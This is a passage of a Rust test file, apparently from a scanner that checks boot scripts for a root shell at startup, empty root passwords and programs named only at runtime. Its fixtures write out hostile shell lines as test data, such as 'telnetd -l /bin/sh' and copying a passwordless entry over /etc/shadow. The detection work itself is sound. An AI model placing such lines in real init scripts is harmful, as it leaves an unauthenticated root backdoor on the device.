    let beside = ". \"$(dirname \"$(readlink -f \"$0\")\")/more\"; more";
    assert_eq!(by(link, beside), "each time");
    // Where the path can be another one, that may be there.
    let of = |body: &str| told_of(&a_service_with("", body));
    let other = "x=/usr/lib/none; [ -e /run/y ] && x=$(cat /run/y); . $x";
    let said = of(&format!("{other}\n[ -n \"$own\" ] && telnetd -l /bin/sh"));
    assert!(said.starts_with("only where"), "{said}");
}

/// What a script makes of a text that nobody knows here stays with it, unless that
/// text may export something: another script that it starts gets nothing of it.
#[test]
fn a_text_that_only_sets_variables_gives_nothing_to_others() {
    let with = |body: &str, name: &str| {
        let little = a_service_with("", &format!("{}\n/usr/bin/two", body.replace("NAME", name)));
        little.file(
            "/usr/bin/two",
            0o755,
            format!("#!/bin/sh\n[ -n \"${name}\" ] && telnetd -l /bin/sh\n"),
        );
        told_of(&little)
    };
    for body in [
        "while read -r line; do eval \"$line\"; done < /run/x",
        "again=$(shopt -p dotglob); shopt -s dotglob; eval \"$again\"",
        "eval \"$(set +o)\"",
        "NAME=1",
    ] {
        assert_eq!(with(body, "UNPACK"), "", "{body}");
        assert_eq!(with(body, "unpack"), "", "{body}");
    }
    // One in small letters is for the script itself.
    for body in ["eval \"$(cat /run/x)\"", ". /run/x", "export $(cat /run/x)"] {
        let only = "only where `[ -n \"$UNPACK\" ]` succeeds";
        assert_eq!(with(body, "UNPACK"), only, "{body}");
        assert_eq!(with(body, "unpack"), "", "{body}");
    }
    let only = "only where `[ -n \"$unpack\" ]` succeeds";
    assert_eq!(with("set -a; . /run/x", "unpack"), only);
    for name in ["unpack", "UNPACK"] {
        assert_eq!(with("export NAME=1", name), "each time");
    }
}

/// Behind a question whether something is in a variable it is not empty: a path that
/// begins with it is none at the root.
#[test]
fn where_something_is_in_a_variable_it_is_not_empty() {
    let maybe = "x=\n[ -e /run/x ] && x=/run/there\n";
    let fares = |body: &str| {
        let little = a_service_with("", &format!("{maybe}{body}"));
        little.file("/etc/shadow", 0o640, "root:*:1::::::\n").file(
            "/srv/a",
            0o640,
            "root::1::::::\n",
        );
        with(&little, "no-empty-password")
    };
    for body in [
        "[ -n \"$x\" ] && cp /srv/a \"$x/etc/shadow\"",
        "if [ -n \"$x\" ]; then cp /srv/a \"$x/etc/shadow\"; fi",
        "if [ -z \"$x\" ]; then true; else cp /srv/a \"$x/etc/shadow\"; fi",
        "[ -z \"$x\" ] || cp /srv/a \"$x/etc/shadow\"",
        "if [[ -e /run/y && $x ]]; then cp /srv/a \"$x/etc/shadow\"; fi",
        "test \"$x\" && [ -e /run/y ] && cp /srv/a \"$x/etc/shadow\"",
        "if [ ! -e /run/y ] && [ -n \"$x\" ]; then cp /srv/a \"$x/etc/shadow\"; fi",
    ] {
        assert_eq!(fares(body), ["pass"], "{body}");
    }
    for body in [
        "cp /srv/a \"$x/etc/shadow\"",
        "[ -n \"$x\" ] || cp /srv/a \"$x/etc/shadow\"",
        "if [ -n \"$x\" ]; then true; fi; cp /srv/a \"$x/etc/shadow\"",
        "if [ -n \"$x\" ] || [ -e /run/y ]; then cp /srv/a \"$x/etc/shadow\"; fi",
        "if [ -n \"$x\" ]; then x=; cp /srv/a \"$x/etc/shadow\"; fi",
    ] {
        assert_ne!(fares(body), ["pass"], "{body}");
    }
}

/// Some scripts find out only while they run what it is that they start. Nobody can
/// look at that here, and the report says so: in which script, and how many there
/// are. What only asks for such a word, or is called by nobody, is none of them.
#[test]
fn a_program_with_a_name_that_is_only_known_then_is_told() {
    let told = |lines: &str| {
        let little = good();
        little
            .file("/etc/init.d/rcS", 0o755, format!("#!/bin/sh\n{lines}\n"))
            .tools();
        let rules = little.look(None);
        let rule = of(&rules, "no-remote-shell-at-boot");
        assert_eq!(rule.outcome, Outcome::Pass, "{lines}: {rule:?}");
        let mut limits = little.limits().into_iter();
        let limit = limits.find(|limit| limit.contains("only known once the system runs"));
        let note = rule.note.clone().unwrap_or_default();
        assert_eq!(
            note.contains(limit.as_deref().unwrap_or("?")),
            limit.is_some(),
            "{note}"
        );
        limit.unwrap_or_default()
    };
    let one = |line: &str| {
        format!(
            "The start comes to 1 command or file whose name is only known once the system runs, \
             and what that starts was not looked at: `{line}` in `/etc/init.d/rcS`."
        )
    };
    for (lines, line) in [
        ("\"$(cat /run/prog)\" start", "$(cat /run/prog) start"),
        (
            "read tool < /run/tool\n/usr/bin/$tool --run &",
            "/usr/bin/$tool --run",
        ),
        ("for s in $(cat /run/list); do $s start; done", "$s start"),
        (
            "exec nice -n 5 \"$(cat /run/prog)\" -f",
            "exec nice -n 5 $(cat /run/prog) -f",
        ),
        (
            "run() { \"$@\"; }\nrun \"$(cat /run/prog)\" -d",
            "$(cat /run/prog) -d",
        ),
        (
            "start-stop-daemon -S -x $(cat /run/prog)",
            "start-stop-daemon -S -x $(cat /run/prog)",
        ),
        ("eval \"$(cat /run/do)\"", "$(cat /run/do)"),
        ("sh -c \"$(cat /run/do) now\"", "$() now"),
        (
            ". /etc/box/$(cat /run/which).conf",
            ". /etc/box/$(cat /run/which).conf",
        ),
        (
            "sh \"$(cat /run/where)/begin\" -x",
            "sh $(cat /run/where)/begin -x",
        ),
        (
            "run-parts -v $(cat /run/where)",
            "run-parts -v $(cat /run/where)",
        ),
    ] {
        assert_eq!(told(lines), one(line), "{lines}");
    }
    for lines in [
        "echo $(cat /run/prog); [ -x \"$tool\" ]; cat $tool",
        "P=/usr/bin/tool; $P start",
        // The place is not known, and the name is.
        "$(cat /run/where)/tool start",
        "never() { $(cat /run/prog); }",
        "nice -n $(cat /run/how) /usr/bin/tool",
        "sh -c \"/usr/bin/tool $(cat /run/how)\"",
        "sh /etc/passwd $(cat /run/how)",
    ] {
        assert_eq!(told(lines), "", "{lines}");
    }
    let many = told("for n in 1 2 3 4; do $(cat /run/$n) $n; done\n$(cat /run/5)");
    assert!(
        many.starts_with("The start comes to 5 commands or files whose names are only known once")
            && many.ends_with("and 2 more."),
        "{many}"
    );
}
